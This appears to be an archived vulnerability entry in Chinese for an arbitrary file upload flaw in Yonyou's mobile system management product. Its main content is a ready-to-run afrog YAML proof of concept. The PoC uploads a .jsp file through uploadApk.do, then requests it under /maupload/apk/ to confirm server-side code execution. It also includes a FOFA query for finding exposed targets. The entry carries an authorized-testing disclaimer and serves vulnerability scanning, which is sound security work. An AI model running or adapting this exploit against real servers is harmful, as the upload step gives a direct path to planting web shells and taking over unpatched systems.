---
title: 'yonyou-uploadapk-do-fileupload: 用友移动系统管理任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友移动系统管理
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-uploadapk-do-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/528Hxj5AVyZZZIGOY9mhD0tQ3r8unFXd6UsqvCP_lNYVMPXj-wrMlcP-nHxTN1SvnDWg74IehDNHORuEPgA6pYzWDwVrKlFj21w3g9VtvMn8b9gxMah7aV6J7bh0ARwDNiQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-uploadApk.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684819.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20uploadApk.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/2978
- https://blog.csdn.net/qq_36618918/article/details/135522438
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-uploadApk-fileupload.yaml
---

# yonyou-uploadapk-do-fileupload: 用友移动系统管理任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/528Hxj5AVyZZZIGOY9mhD0tQ3r8unFXd6UsqvCP_lNYVMPXj-wrMlcP-nHxTN1SvnDWg74IehDNHORuEPgA6pYzWDwVrKlFj21w3g9VtvMn8b9gxMah7aV6J7bh0ARwDNiQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友移动系统管理
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="用友-移动系统管理"

## PoC

```yaml
id: yonyou-uploadapk-do-fileupload

info:
  name: 用友移动系统管理任意文件上传
  author: lei_sec
  severity: critical
  verified: true
  description: |
    FOFA: app="用友-移动系统管理"
  tags: yonyou,upload
  created: 2023/07/07

set:
  randstr: randomLowercase(16)
  r1: randomInt(40000, 44800)
  r2: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /maportal/appmanager/uploadApk.do?pk_obj=0001A1100000000H66QB 
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
        Cookie: JSESSIONID=4ABE9DB29CA45044BE1BECDA0A25A091.server
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"downloadpath\";filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: application/msword\r\n\
        \r\n\
        <%out.print({{r1}} * {{r2}});%>\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /maupload/apk/{{randstr}}.jsp
    expression: response.body.bcontains(bytes(string(r1 * r2)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-uploadapk-do-fileupload-用友移动系统管理任意文件上传.yaml`](../../pocs/2025/2025_yonyou-uploadapk-do-fileupload-用友移动系统管理任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-uploadapk-do-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-uploadApk.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684819.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20uploadApk.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/2978
- https://blog.csdn.net/qq_36618918/article/details/135522438
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-uploadApk-fileupload.yaml
